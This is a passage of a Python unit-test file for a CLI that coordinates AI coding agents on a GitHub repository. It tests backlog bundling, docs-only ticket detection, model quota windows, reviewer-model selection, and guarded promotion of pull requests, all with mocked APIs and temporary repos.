        self.assertFalse(is_non_code({"labels": [], "title": "Session search"}, empty))

        docs_only = {"code": [], "docs": ["docs/recipes/keyboard-and-focus.md"], "reference": []}
        tracked = ["app.ts", "docs/guide.md"]
        # Without more context a ticket whose only edit target is a doc is docs-only.
        self.assertTrue(is_non_code({"labels": []}, docs_only))
        # An outside doc that is not in the repo does not make a feature ticket docs-only...
        self.assertFalse(is_non_code({"labels": []}, docs_only, tracked_repo_files=tracked))
        # ...unless the ticket says to create it.
        self.assertTrue(
            is_non_code(
                {"labels": []},
                docs_only,
                text="Title\nCreate docs/recipes/keyboard-and-focus.md with the recipe.",
                tracked_repo_files=tracked,
            )
        )
        tracked_doc = {"code": [], "docs": ["docs/guide.md"], "reference": []}
        # Compact app + verification criteria + no doc to write: a code slice.
        self.assertFalse(
            is_non_code(
                {"labels": []},
                tracked_doc,
                text="Session search\nThe list filters as you type; docs/guide.md shows the idea.\n"
                "- [ ] verify is clean and tests pass.",
                tracked_repo_files=tracked,
                shared_surface=["app.ts"],
            )
        )
        self.assertTrue(
            is_non_code(
                {"labels": []},
                tracked_doc,
                text="Guide refresh\nUpdate docs/guide.md with the new flow.\n- [ ] tests pass.",
                tracked_repo_files=tracked,
                shared_surface=["app.ts"],
            )
        )

    def test_backlog_sample_style_reading_footers_do_not_lock_or_block_bundles(self) -> None:
        """Reading footers and verify commands neither lock feature tickets nor stop bundling."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            (root / "docs" / "research").mkdir(parents=True)
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")
            for name in (
                "app.contract",
                "app.ts",
                "app.json",
                "exact.mjs",
                "AGENTS.md",
                "GLOSSARY.md",
                "docs/research/sample-api-server.md",
            ):
                (root / name).write_text("x\n", encoding="utf-8")
            cfg_dir = root / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            (cfg_dir / "coordinator.json").write_text(
                json.dumps(
                    {
                        "shared_contract_patterns": [
                            "app.contract",
                            "app.ts",
                            "app.json",
                            "exact.mjs",
                        ]
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(root), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(root), "commit", "-m", "init"], check=True, capture_output=True
            )
            # GraphQL is paused, so the backlog reads issues and PRs over REST.
            self.cli.update_gh_meta_cache(
                root,
                graphql_cooldown_until=time.time() + 600,
                graphql_cooldown_reason="low_budget",
                graphql_remaining=400,
                graphql_limit=5000,
            )

            footer = (
                "Read `AGENTS.md`, `GLOSSARY.md`, `docs/adr/` and "
                "`docs/research/sample-api-server.md` first."
            )
            verify = (
                "- [ ] `bun exact.mjs verify` is clean on web, with tests against the fake server."
            )

            def issue(number: int, title: str, body: str, labels: list[str]) -> dict[str, Any]:
                return {
                    "number": number,
                    "title": title,
                    "body": body,
                    "state": "open",
                    "labels": [{"name": name} for name in labels],
                    "assignees": [],
                    "html_url": f"https://github.com/acme-org/widget-api/issues/{number}",
                    "parent_issue_url": (
                        "https://api.github.com/repos/acme-org/widget-api/issues/1"
                    ),
                    "issue_dependencies_summary": {"blocked_by": 0},
                }

            def feature(number: int, title: str, extra: str = "") -> dict[str, Any]:
                body = (
                    f"{title} for the mobile client.{extra}\n\n## Acceptance criteria\n"
                    f"- [ ] The flow works end to end.\n{verify}\n\n{footer}\n"
                )
                return issue(number, title, body, ["ready-for-agent"])

            issues = [
                feature(11, "Rename sessions"),
                feature(16, "Pin and archive sessions"),
                feature(18, "Session search"),
                feature(
                    44,
                    "Keyboard shortcuts",
                    " Exact declares shortcuts with `aria-keyshortcuts` "
                    "(`bun exact.mjs docs keyboard shortcut`; "
                    "`docs/recipes/keyboard-and-focus.md`).",
                ),
                issue(
                    45,
                    "Document the streaming endpoints",
                    "## What to build\n`docs/research/sample-api-server.md` lists only the "
                    f"endpoints we use today. Extend the note.\n\n{footer}\n",
                    ["documentation"],
                ),
                issue(
                    52,
                    "Spike: push transport",
                    f"Try two transports. No production code is merged.\n\n{footer}\n",
                    ["spike"],
                ),
            ]
            open_prs: dict[int, dict[str, Any]] = {
                61: {
                    "title": "docs: expand API server note",
                    "branch": "docs/api-server-note",
                    "files": ["docs/research/sample-api-server.md"],
                }
            }

            def fake_rest(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                if "/issues?" in endpoint:
                    return issues if "page=1" in endpoint or "page=" not in endpoint else []
                if "/pulls?state=open" in endpoint:
                    return [
                        {
                            "number": num,
                            "title": pr["title"],
                            "body": "",
                            "draft": True,
                            "head": {"ref": pr["branch"], "sha": f"{num:040d}"},
                            "base": {"ref": "main"},
                            "user": {"login": "dev-user", "type": "User"},
                        }
                        for num, pr in sorted(open_prs.items())
                    ]
                for num, pr in open_prs.items():
                    if f"/pulls/{num}/files" in endpoint:
                        return [{"filename": f} for f in pr["files"]]
                if "check-runs" in endpoint or endpoint.endswith("/status"):
                    return {}
                return []

            def run_backlog() -> dict[str, Any]:
                buf = io.StringIO()
                with (
                    mock.patch.object(self.cli, "gql", side_effect=AssertionError("paused")),
                    mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
                    redirect_stdout(buf),
                ):
                    rc = self.cli.main(["--repo-dir", str(root), "backlog", "--json", "--no-cache"])
                self.assertEqual(rc, 0)
                return json.loads(buf.getvalue())

            out = run_backlog()
            self.assertEqual(out["active_edit_files"], {"docs/research/sample-api-server.md": [61]})
            ready = {r["number"]: r for r in out["dispatchable_ready"]}
            self.assertEqual(sorted(ready), [11, 16, 18, 44, 45, 52])

            # 1. Feature tickets are not locked by the open docs PR they only cite as reading.
            for num in (11, 16, 18, 44):
                self.assertEqual(ready[num]["mentioned_locked_files"], [], num)
                self.assertEqual(ready[num]["mentioned_active_edit_files"], [], num)
                self.assertEqual(ready[num]["code_overlap_files"], [], num)
                self.assertEqual(ready[num]["doc_overlap_files"], [], num)
                self.assertFalse(ready[num]["non_code_ticket"], num)
                self.assertEqual(ready[num]["epic"], 1)
                # mentioned_files still lists everything the ticket names.
                self.assertIn("docs/research/sample-api-server.md", ready[num]["mentioned_files"])

            # 2. They bundle on the inferred shared files; the docs and spike tickets do not.
            bundles = out["bundle_candidates"]
            self.assertEqual([b["issues"] for b in bundles], [[11, 16], [18, 44]])
            for b in bundles:
                self.assertEqual(b["overlap_source"], "shared_contract")
                self.assertEqual(b["active_edit_overlaps"], [])
                self.assertEqual(b["area"], "epic:#1")
                self.assertIn("app.contract", b["shared_files"])
                self.assertIn("app.ts", b["shared_files"])
            self.assertTrue(ready[45]["non_code_ticket"])
            self.assertTrue(ready[52]["non_code_ticket"])

            # 3. The docs ticket really edits the note, so it is still locked by PR #61.
            self.assertEqual(
                ready[45]["mentioned_locked_files"],
                [{"path": "docs/research/sample-api-server.md", "prs": [61]}],
            )
            self.assertEqual(ready[45]["doc_overlap_files"], ["docs/research/sample-api-server.md"])
            self.assertEqual(ready[52]["mentioned_locked_files"], [])

            # 4. A code PR editing app.ts shows up on the shared-surface bundles.
            open_prs[65] = {
                "title": "feat: theme",
                "branch": "feat/theme",
                "files": ["app.ts"],
            }
            out2 = run_backlog()
            self.assertEqual(out2["active_edit_files"]["app.ts"], [65])
            bundles2 = out2["bundle_candidates"]
            self.assertEqual([b["issues"] for b in bundles2], [[11, 16], [18, 44]])
            for b in bundles2:
                self.assertEqual(b["active_edit_overlaps"], ["app.ts"])
            ready2 = {r["number"]: r for r in out2["dispatchable_ready"]}
            self.assertEqual(ready2[11]["mentioned_locked_files"], [])

    def test_bundle_candidates_accept_body_text_and_active_edit_files_directly(self) -> None:
        cfg = {"shared_contract_patterns": ["app.contract", "app.ts"]}
        tracked = ["app.contract", "app.ts", "docs/research/api.md", "AGENTS.md"]
        footer = "Read `AGENTS.md` and `docs/research/api.md` first."
        ready = [
            self._ready(
                11,
                title="Rename sessions",
                body=f"- [ ] `bun exact.mjs verify` is clean.\n\n{footer}",
                mentioned_files=["AGENTS.md", "docs/research/api.md", "exact.mjs"],
            ),
            self._ready(
                16,
                title="Pin sessions",
                body=f"- [ ] tests pass.\n\n{footer}",
                mentioned_files=["AGENTS.md", "docs/research/api.md"],
            ),
            self._ready(
                45,
                title="Docs: extend the API note",
                body=f"Extend docs/research/api.md.\n\n{footer}",
                mentioned_files=["AGENTS.md", "docs/research/api.md"],
            ),
        ]
        out = self.cli._compute_bundle_candidates(
            ready, cfg=cfg, tracked_repo_files=tracked, active_edit_files={"app.contract": [65]}
        )
        self.assertEqual([c["issues"] for c in out], [[11, 16]])
        self.assertEqual(out[0]["overlap_source"], "shared_contract")
        self.assertEqual(out[0]["active_edit_overlaps"], ["app.contract"])
        # Without the body, the same file names alone read as docs-only tickets.
        for rec in ready:
            rec.pop("body")
        self.assertEqual(
            self.cli._compute_bundle_candidates(ready, cfg=cfg, tracked_repo_files=tracked), []
        )

    def test_quota_window_kind_classification(self) -> None:
        kind = self.cli.classify_quota_window_kind
        now = 1_800_000_000.0
        iso = lambda offset_h: datetime.fromtimestamp(  # noqa: E731
            now + offset_h * 3600, tz=timezone.utc
        ).strftime("%Y-%m-%dT%H:%M:%SZ")
        self.assertEqual(kind("5h"), "5h")
        self.assertEqual(kind("PT5H"), "5h")
        self.assertEqual(kind("7d"), "7d")
        self.assertEqual(kind("168h"), "7d")
        self.assertEqual(kind("20h"), "20h")
        self.assertEqual(kind("", "Weekly Limit Remaining"), "7d")
        self.assertEqual(kind("", "Five Hour Limit Remaining"), "5h")
        # No declared window: the reset horizon decides (more than 6h away means weekly).
        self.assertEqual(kind(reset_time=iso(68), now_ts=now), "7d")
        self.assertEqual(kind(reset_time=iso(2.8), now_ts=now), "5h")
        self.assertEqual(kind(reset_time=iso(6), now_ts=now), "5h")
        self.assertEqual(kind(), "")

    def test_weekly_window_bounds_models_and_drives_cross_family_reserve(self) -> None:
        """A fresh 5h window never hides a low weekly cap, and <15% families show reserve."""
        now = time.time()

        def iso(offset_h: float) -> str:
            return datetime.fromtimestamp(now + offset_h * 3600, tz=timezone.utc).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            )

        gem_5h, gem_week, third_week, third_5h = iso(2.8), iso(145), iso(68), iso(5)
        catalog = {
            "response": {
                "models": {
                    "gemini-pro-high": {"model": "M1"},
                    "claude-opus-high": {"model": "M2"},
                    "gpt-4o-high": {"model": "M3"},
                }
            }
        }
        cascade = {
            "clientModelConfigs": [
                {
                    "label": "Gemini 2.5 Pro (High)",
                    "modelOrAlias": {"model": "M1"},
                    "quotaInfo": {"remainingFraction": 0.85, "resetTime": gem_5h},
                },
                {
                    "label": "Claude Opus 4.6 (High)",
                    "modelOrAlias": {"model": "M2"},
                    "quotaInfo": {"remainingFraction": 0.14, "resetTime": third_week},
                },
                {
                    "label": "GPT-4o (High)",
                    "modelOrAlias": {"model": "M3"},
                    "quotaInfo": {"remainingFraction": 0.14, "resetTime": third_week},
                },
            ]
        }
        summary = {
            "response": {
                "groups": [
                    {"displayName": "About quotas", "description": "No buckets here."},
                    {
                        "displayName": "Gemini Models",
                        "description": "Models within this group: Gemini 2.5 Pro (High)",
                        "buckets": [
                            {
                                "bucketId": "gemini-weekly",
                                "displayName": "Weekly Limit Remaining",
                                "window": "7d",
                                "remainingFraction": 0.37,
                                "resetTime": gem_week,
                            },
                            {
                                "bucketId": "gemini-5h",
                                "displayName": "Five Hour Limit Remaining",
                                "window": "5h",
                                "remainingFraction": 0.85,
                                "resetTime": gem_5h,
                            },
                        ],
                    },
                    {
                        "displayName": "Claude and GPT models",
                        "description": (
                            "Models within this group: Claude Opus 4.6 (High), GPT-4o (High)"
                        ),
                        "buckets": [
                            {
                                "bucketId": "3p-weekly",
                                "window": "7d",
                                "remainingFraction": 0.14,
                                "resetTime": third_week,
                            },
                            {
                                "bucketId": "3p-5h",
                                "window": "5h",
                                "remainingFraction": 1.0,
                                "resetTime": third_5h,
                            },
                        ],
                    },
                ]
            }
        }

        def rpc(with_summary: bool):
            def _call(method: str, body: Any = None) -> Any:
                if method == "GetAvailableModels":
                    return catalog
                if method == "GetCascadeModelConfigData":
                    return cascade
                if method == "RetrieveUserQuotaSummary":
                    return summary if with_summary else None
                raise AssertionError(method)

            return _call

        with mock.patch.object(self.cli, "_call_ls_rpc", side_effect=rpc(True)):
            models = {m["catalog_id"]: m for m in self.cli.discover_available_models()}
        gem = models["gemini-pro-high"]
        self.assertEqual((gem["weekly_pct"], gem["five_hour_pct"]), (37, 85))
        self.assertEqual(gem["pct"], 37)
        self.assertEqual(gem["window_kind"], "7d")
        self.assertEqual(gem["reset_time"], gem_week)
        self.assertEqual(gem["weekly_reset_time"], gem_week)
        self.assertEqual(gem["five_hour_reset_time"], gem_5h)
        self.assertEqual(gem["quota_pool"], "Gemini Models")
        self.assertEqual(gem["quota_source"], "quota_summary")
        for cid in ("claude-opus-high", "gpt-4o-high"):
            self.assertEqual(models[cid]["pct"], 14)
            self.assertEqual(models[cid]["weekly_pct"], 14)
            self.assertEqual(models[cid]["five_hour_pct"], 100)
            self.assertEqual(models[cid]["quota_pool"], "Claude and GPT models")

        decision = self.cli.select_reviewer_model(
            list(models.values()),
            dev_model="gemini-pro-high",
            role="adv-rev",
            cross_family_review=True,
            min_quota_pct=15,
        )
        self.assertTrue(decision["quota_fallback"])
        self.assertEqual(decision["recommended"]["catalog_id"], "gemini-pro-high")
        status = decision["cross_family_status"]
        self.assertEqual(status["state"], "reserve")
        self.assertEqual(status["families_below_floor"], ["Claude", "OpenAI"])
        self.assertEqual(status["healthy_families"], ["Gemini"])
        self.assertEqual(status["next_reset_time"], third_week)

        off = self.cli.compute_cross_family_status(
            list(models.values()), cross_family_review=False, min_quota_pct=15
        )
        self.assertEqual(off["state"], "off")
        healthy = self.cli.compute_cross_family_status(
            list(models.values()), cross_family_review=True, min_quota_pct=10
        )
        self.assertEqual(healthy["state"], "on")

        # Hosts without the quota summary still label the single window they report.
        with mock.patch.object(self.cli, "_call_ls_rpc", side_effect=rpc(False)):
            single = {m["catalog_id"]: m for m in self.cli.discover_available_models()}
        self.assertEqual(single["gemini-pro-high"]["pct"], 85)
        self.assertEqual(single["gemini-pro-high"]["window_kind"], "5h")
        self.assertEqual(single["gemini-pro-high"]["five_hour_pct"], 85)
        self.assertIsNone(single["gemini-pro-high"]["weekly_pct"])
        self.assertEqual(single["claude-opus-high"]["window_kind"], "7d")
        self.assertEqual(single["claude-opus-high"]["weekly_pct"], 14)
        self.assertEqual(single["claude-opus-high"]["quota_source"], "model_config")


class ReadySettleAnchorPromoteReadyAndWatchTests(unittest.TestCase):
    """v0.3.11: post-Ready settle anchor, guarded promote-ready, and the REST-first watch."""

    @classmethod
    def setUpClass(cls) -> None:
        cls.cli = load_coord_cli()

    def _repo(self, tmp: str, cfg: dict[str, Any] | None = None) -> Path:
        root = Path(tmp) / "repo"
        root.mkdir()
        init_git_repo(root, "https://github.com/acme-org/widget-api.git")
        cfg_dir = root / ".agents" / "coordinator"
        cfg_dir.mkdir(parents=True)
        (cfg_dir / "coordinator.json").write_text(json.dumps(cfg or {}), encoding="utf-8")
        return root

    def _write_takeover(self, root: Path, pr: int, ts: str, issue: int = 21) -> None:
        rt = root / ".agents" / "coordinator" / "runtime"
        rt.mkdir(parents=True, exist_ok=True)
        with (rt / "transitions.jsonl").open("a", encoding="utf-8") as fh:
            row = {"seq": 1, "ts": ts, "issue": issue, "pr": pr, "event": "TAKEOVER"}
            fh.write(json.dumps(row) + "\n")

    def _pr_node(
        self, *, draft: bool, committed: str, ci_done: str, number: int = 101
    ) -> dict[str, Any]:
        oid = "1111111" + ("a" * 33)
        return {
            "number": number,
            "title": "feat: leaf endpoint (#21)",
            "body": "Closes #21",
            "url": f"https://github.com/acme-org/widget-api/pull/{number}",
            "isDraft": draft,
            "reviewDecision": None,
            "mergeStateStatus": "CLEAN",
            "baseRefName": "main",
            "headRefName": "feat/21-leaf",
            "headRefOid": oid,
            "author": {"login": "leaddev"},
            "labels": {"pageInfo": {"hasNextPage": False}, "nodes": []},
            "closingIssuesReferences": {
                "pageInfo": {"hasNextPage": False},
                "nodes": [
                    {
                        "number": 21,
                        "labels": {"pageInfo": {"hasNextPage": False}, "nodes": []},
                    }
                ],
            },
            "assignees": {"nodes": []},
            "reviewRequests": {"nodes": []},
            "commits": {
                "nodes": [
                    {
                        "commit": {
                            "oid": oid,
                            "committedDate": committed,
                            "statusCheckRollup": {
                                "state": "SUCCESS",
                                "contexts": {
                                    "nodes": [
                                        {
                                            "__typename": "CheckRun",
                                            "name": "unit-tests",
                                            "status": "COMPLETED",
                                            "conclusion": "SUCCESS",
                                            "startedAt": committed,
                                            "completedAt": ci_done,
                                        }
                                    ]
                                },
                            },
                        }
                    }
                ]
            },
            "reviewThreads": {"nodes": []},
            "reviews": {"nodes": []},
            "comments": {"nodes": []},
            "files": {"pageInfo": {"hasNextPage": False}, "nodes": [{"path": "src/leaf.py"}]},
        }

    def _run_prs(
        self,
        root: Path,
        node: dict[str, Any],
        now: str,
        *,
        rest: Any = None,
        extra_args: tuple[str, ...] = (),
    ) -> dict[str, Any]:
        now_dt = datetime.fromisoformat(now.replace("Z", "+00:00"))
        buf = io.StringIO()
        with (
            mock.patch.object(
                self.cli, "_fetch_open_prs_with_fallback", return_value=([node], None)
            ),
            mock.patch.object(self.cli, "_utc_now", return_value=now_dt),
            mock.patch.object(
                self.cli,
                "gh_rest_json",
                side_effect=rest or AssertionError("no REST call expected"),
            ),
            redirect_stdout(buf),
        ):
            rc = self.cli.main(
                ["--repo-dir", str(root), "prs", "--json", "--no-fetch", "--no-cache", *extra_args]
            )
        self.assertEqual(rc, 0)
        return json.loads(buf.getvalue())[0]

    def test_settle_clock_starts_at_the_later_of_ci_done_and_ready_flip(self) -> None:
        ci_done = "2026-11-07T12:02:00Z"
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            ready_node = self._pr_node(
                draft=False, committed="2026-11-07T12:00:00Z", ci_done=ci_done
            )

            # A Draft PR has no ready time, and its CI finishing does not start a review window.
            draft_row = self._run_prs(
                root,
                self._pr_node(draft=True, committed="2026-11-07T12:00:00Z", ci_done=ci_done),
                "2026-11-07T12:27:00Z",
            )
            self.assertIsNone(draft_row["ready_for_review_utc"])

            # CI finished at 12:02 while the PR was a Draft; it was promoted at 12:28. Two
            # minutes later the window is not over, although CI is 28 minutes old.
            self._write_takeover(root, 101, "2026-11-07T12:28:00Z")
            row = self._run_prs(root, ready_node, "2026-11-07T12:30:00Z")
            self.assertEqual(row["ready_for_review_utc"], "2026-11-07T12:28:00+00:00")
            self.assertEqual(row["latest_signal_utc"], "2026-11-07T12:28:00+00:00")
            self.assertEqual(row["settle_seconds_remaining"], 180)
            self.assertFalse(row["ci_settled_5m"])
            self.assertTrue(str(row["next_action"]).startswith("WAITING_5M_BOT_SETTLE"))

            # Five minutes after the flip the window is over.
            later = self._run_prs(root, ready_node, "2026-11-07T12:33:00Z")
            self.assertEqual(later["settle_seconds_remaining"], 0)
            self.assertTrue(later["ci_settled_5m"])

            # A fix commit after the flip re-anchors on its own CI completion.
            fix_node = self._pr_node(
                draft=False, committed="2026-11-07T12:40:00Z", ci_done="2026-11-07T12:44:00Z"
            )
            fixed = self._run_prs(root, fix_node, "2026-11-07T12:45:00Z")
            self.assertEqual(fixed["latest_signal_utc"], "2026-11-07T12:44:00+00:00")
            self.assertEqual(fixed["settle_seconds_remaining"], 240)
            self.assertEqual(fixed["ready_for_review_utc"], "2026-11-07T12:28:00+00:00")

            # settle_seconds: 0 still settles at once.
            zero = self._run_prs(
                root, ready_node, "2026-11-07T12:28:05Z", extra_args=("--settle-seconds", "0")
            )
            self.assertEqual(zero["settle_seconds_remaining"], 0)
            self.assertTrue(zero["ci_settled_5m"])

    def test_ready_flip_made_by_hand_is_read_from_rest_events_once(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            node = self._pr_node(
                draft=False, committed="2026-11-07T12:00:00Z", ci_done="2026-11-07T12:02:00Z"
            )
            calls: list[str] = []

            def fake_rest(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                calls.append(endpoint)
                if "/issues/101/events" in endpoint:
                    return [
                        {"event": "labeled", "created_at": "2026-11-07T12:01:00Z"},
                        {"event": "ready_for_review", "created_at": "2026-11-07T12:10:00Z"},
                        {"event": "convert_to_draft", "created_at": "2026-11-07T12:15:00Z"},
                        {"event": "ready_for_review", "created_at": "2026-11-07T12:29:00Z"},
                    ]
                raise AssertionError(f"unexpected REST call: {endpoint}")

            row = self._run_prs(root, node, "2026-11-07T12:30:00Z", rest=fake_rest)
            self.assertEqual(row["ready_for_review_utc"], "2026-11-07T12:29:00+00:00")
            self.assertEqual(row["settle_seconds_remaining"], 240)
            self.assertEqual(len(calls), 1)
            # Same PR and head commit: answered from gh_meta_cache.json, no API call.
            again = self._run_prs(root, node, "2026-11-07T12:31:00Z")
            self.assertEqual(again["ready_for_review_utc"], "2026-11-07T12:29:00+00:00")
            self.assertEqual(again["settle_seconds_remaining"], 180)
            # With settle_seconds 0 there is no window to anchor, so no lookup happens.
            with tempfile.TemporaryDirectory() as tmp2:
                root2 = self._repo(tmp2, {"settle_seconds": 0})
                zero = self._run_prs(root2, node, "2026-11-07T12:30:00Z")
                self.assertIsNone(zero["ready_for_review_utc"])
                self.assertTrue(zero["ci_settled_5m"])

    def _row(self, **over: Any) -> dict[str, Any]:
        row = {
            "number": 101,
            "title": "feat: leaf endpoint (#21)",
            "author": "leaddev",
            "head_oid": "1111111" + ("a" * 33),
            "is_draft": True,
            "verified_local_gate_on_head": True,
            "adv_lgtm_on_head": True,
            "effective_adv_lgtm": True,
            "pure_main_merge_since_adv_lgtm": False,
            "needs_adv_rereview": False,
            "failing_checks": [],
            "pending_checks": [],
            "passing_checks_count": 4,
            "unresolved_human_threads": [],
            "unresolved_bot_threads": [],
            "closing_issues": [21],
            "related_issues": [21],
            "next_action": "DRAFT_INTERNAL_LOOP",
            "ci_settled_5m": True,
            "settle_seconds_remaining": 0,
        }
        row.update(over)
        return row

    def _promote(
        self, root: Path, rows: list[dict[str, Any]], *args: str
    ) -> tuple[int, dict[str, Any], list[list[str]]]:
        gh_calls: list[list[str]] = []

        def fake_gh(gh_cli: str, gh_args: list[str], **_kw: Any) -> str:
            gh_calls.append(list(gh_args))
            return ""

        buf = io.StringIO()
        with (
            mock.patch.object(self.cli, "_compute_pr_rows", return_value=rows),
            mock.patch.object(self.cli, "run_gh_cli", side_effect=fake_gh),
            redirect_stdout(buf),
        ):
            rc = self.cli.main(
                [
                    "--repo-dir",
                    str(root),
                    "promote-ready",
                    "--pr",
                    "101",
                    "--no-fetch",
                    "--json",
                    *args,
                ]
            )
        return rc, json.loads(buf.getvalue()), gh_calls

    def test_promote_ready_refuses_until_every_prerequisite_holds(self) -> None:
        refusals = [
            ({"verified_local_gate_on_head": False}, "LOCAL_GATE_NOT_VERIFIED_ON_HEAD"),
            ({"effective_adv_lgtm": False, "adv_lgtm_on_head": False}, "ADV_LGTM_MISSING"),
            ({"needs_adv_rereview": True}, "NEEDS_ADV_REREVIEW"),
            ({"failing_checks": ["unit-tests:FAILURE"]}, "FAILING_CHECKS"),
            ({"pending_checks": ["e2e"]}, "PENDING_CHECKS"),
            ({"passing_checks_count": 0}, "NO_PASSING_CHECKS"),
            ({"unresolved_human_threads": [{"id": "T1"}]}, "UNRESOLVED_HUMAN_THREADS"),
            ({"unresolved_bot_threads": [{"id": "T2"}]}, "UNRESOLVED_BOT_THREADS"),
        ]
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            transitions = root / ".agents" / "coordinator" / "runtime" / "transitions.jsonl"
            for override, code in refusals:
                rc, out, gh_calls = self._promote(root, [self._row(**override)])
                self.assertEqual(rc, 1, code)
                self.assertEqual([b["code"] for b in out["blockers"]], [code])
                self.assertFalse(out["promoted"])
                self.assertEqual(gh_calls, [], code)
                self.assertFalse(transitions.exists(), code)
            # Several unmet prerequisites are all listed.
            rc, out, gh_calls = self._promote(
                root,
                [self._row(verified_local_gate_on_head=False, pending_checks=["e2e"])],
            )
            self.assertEqual(
                [b["code"] for b in out["blockers"]],
                ["LOCAL_GATE_NOT_VERIFIED_ON_HEAD", "PENDING_CHECKS"],
            )
            # A PR that is not open is refused too.
            rc, out, gh_calls = self._promote(root, [self._row(number=999)])
            self.assertEqual((rc, out["blockers"][0]["code"], gh_calls), (1, "PR_NOT_OPEN", []))
            self.assertFalse(transitions.exists())

    def test_promote_ready_happy_paths_record_takeover_and_anchor_ready_time(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp, {"default_reviewers": ["alice"], "owner_login": "bob"})
            rc, out, gh_calls = self._promote(root, [self._row()], "--request-reviewers")
            self.assertEqual(rc, 0)
            self.assertTrue(out["promoted"])
            self.assertTrue(out["ran_pr_ready"])
            self.assertEqual(gh_calls[0], ["pr", "ready", "101", "-R", "acme-org/widget-api"])
            self.assertEqual(
                gh_calls[1],
                ["pr", "edit", "101", "-R", "acme-org/widget-api", "--add-reviewer", "alice,bob"],
            )
            self.assertEqual(out["reviewers_requested"], ["alice", "bob"])
            self.assertEqual(out["transition"]["event"], "TAKEOVER")
            self.assertEqual(out["transition"]["pr"], 101)
            self.assertEqual(out["transition"]["issue"], 21)
            # The recorded TAKEOVER is what the settle clock reads as the ready time.
            self.assertIn(101, self.cli._read_takeover_times(root))

        with tempfile.TemporaryDirectory() as tmp:
            # A pure merge of main after the LGTM keeps the review valid.
            root = self._repo(tmp)
            rc, out, gh_calls = self._promote(
                root,
                [
                    self._row(
                        adv_lgtm_on_head=False,
                        effective_adv_lgtm=True,
                        pure_main_merge_since_adv_lgtm=True,
                    )
                ],
                "--issue",
                "33",
            )
            self.assertEqual((rc, out["promoted"]), (0, True))
            self.assertEqual(out["transition"]["issue"], 33)
            self.assertEqual(
                [c for c in gh_calls if c[:2] == ["pr", "ready"]],
                [["pr", "ready", "101", "-R", "acme-org/widget-api"]],
            )

        with tempfile.TemporaryDirectory() as tmp:
            # Already Ready (flipped by hand): no `pr ready`, but TAKEOVER is recorded.
            root = self._repo(tmp)
            rc, out, gh_calls = self._promote(root, [self._row(is_draft=False)])
            self.assertEqual((rc, out["promoted"], out["ran_pr_ready"]), (0, True, False))
            self.assertEqual(
                [c for c in gh_calls if tuple(c[:2]) in {("pr", "ready"), ("pr", "edit")}],
                [],
            )
            self.assertIn(101, self.cli._read_takeover_times(root))

        with tempfile.TemporaryDirectory() as tmp:
            # dry_run: prerequisites are checked, nothing is changed.
            root = self._repo(tmp, {"dry_run": True, "default_reviewers": ["alice"]})
            rc, out, gh_calls = self._promote(root, [self._row()], "--request-reviewers")
            self.assertEqual(rc, 0)
            self.assertTrue(out["would_promote"])
            self.assertFalse(out["promoted"])
            self.assertEqual(gh_calls, [])
            self.assertEqual(self.cli._read_takeover_times(root), {})

    def test_hand_recorded_takeover_is_guarded_unless_forced(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            base = ["--repo-dir", str(root), "transition", "--issue", "21", "--pr", "101"]
            takeover = [*base, "--event", "TAKEOVER", "--json"]

            def run(argv: list[str], rows: list[dict[str, Any]] | None) -> int:
                live = (
                    mock.patch.object(
                        self.cli, "_compute_pr_rows", side_effect=AssertionError("no live read")
                    )
                    if rows is None
                    else mock.patch.object(self.cli, "_compute_pr_rows", return_value=rows)
                )
                with live, redirect_stdout(io.StringIO()), mock.patch("sys.stderr", io.StringIO()):
                    return self.cli.main(argv)

            # The check reads live state. A stale snapshot that looks fine does not help.
            self.cli.update_gh_meta_cache(root, open_prs=[self._row()])
            with self.assertRaises(SystemExit) as ctx:
                run(takeover, [self._row(verified_local_gate_on_head=False)])
            self.assertIn("promote-ready --pr 101", str(ctx.exception))
            self.assertIn("LOCAL_GATE_NOT_VERIFIED_ON_HEAD", str(ctx.exception))
            self.assertEqual(self.cli._read_takeover_times(root), {})

            with self.assertRaises(SystemExit) as ctx2:
                run(takeover, [self._row(effective_adv_lgtm=False)])
            self.assertIn("ADV_LGTM_MISSING", str(ctx2.exception))

            # A pull request that is not open cannot be taken over.
            with self.assertRaises(SystemExit) as ctx3:
                run(takeover, [])
            self.assertIn("PR_NOT_OPEN", str(ctx3.exception))
            self.assertEqual(self.cli._read_takeover_times(root), {})

            # Other events for the same PR are not guarded and make no live read.
            self.assertEqual(run([*base, "--event", "DRAFT_PR_OPEN", "--json"], None), 0)
            # --force is the manual recovery path. It makes no live read and needs a reason.
            with self.assertRaises(SystemExit) as ctx4:
                run([*takeover, "--force"], None)
            self.assertIn("--reason", str(ctx4.exception))
            self.assertEqual(
                run([*takeover, "--force", "--reason", "recovering after an outage"], None), 0
            )
            self.assertIn(101, self.cli._read_takeover_times(root))

        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            takeover = [
                "--repo-dir", str(root), "transition", "--issue", "21", "--pr", "101",
                "--event", "TAKEOVER", "--json",
            ]  # fmt: skip
            # Every prerequisite holds in the live read: recorded, with no snapshot at all.
            with (
                mock.patch.object(self.cli, "_compute_pr_rows", return_value=[self._row()]),
                redirect_stdout(io.StringIO()),
            ):
                self.assertEqual(self.cli.main(takeover), 0)
            self.assertIn(101, self.cli._read_takeover_times(root))

    # ----- watch -----

    class _FakeGitHub:
        """A tiny REST server with ETags for the endpoints `watch` polls."""

        def __init__(self) -> None:
            self.pulls: dict[int, dict[str, Any]] = {}
            self.calls: list[tuple[str, int]] = []

        def add_pr(self, number: int, sha: str, *, draft: bool = True) -> None:
            self.pulls[number] = {
                "sha": sha,
                "draft": draft,
                "check_runs": [],
                "reviews": [],
                "inline": [],
                "comments": [],
            }

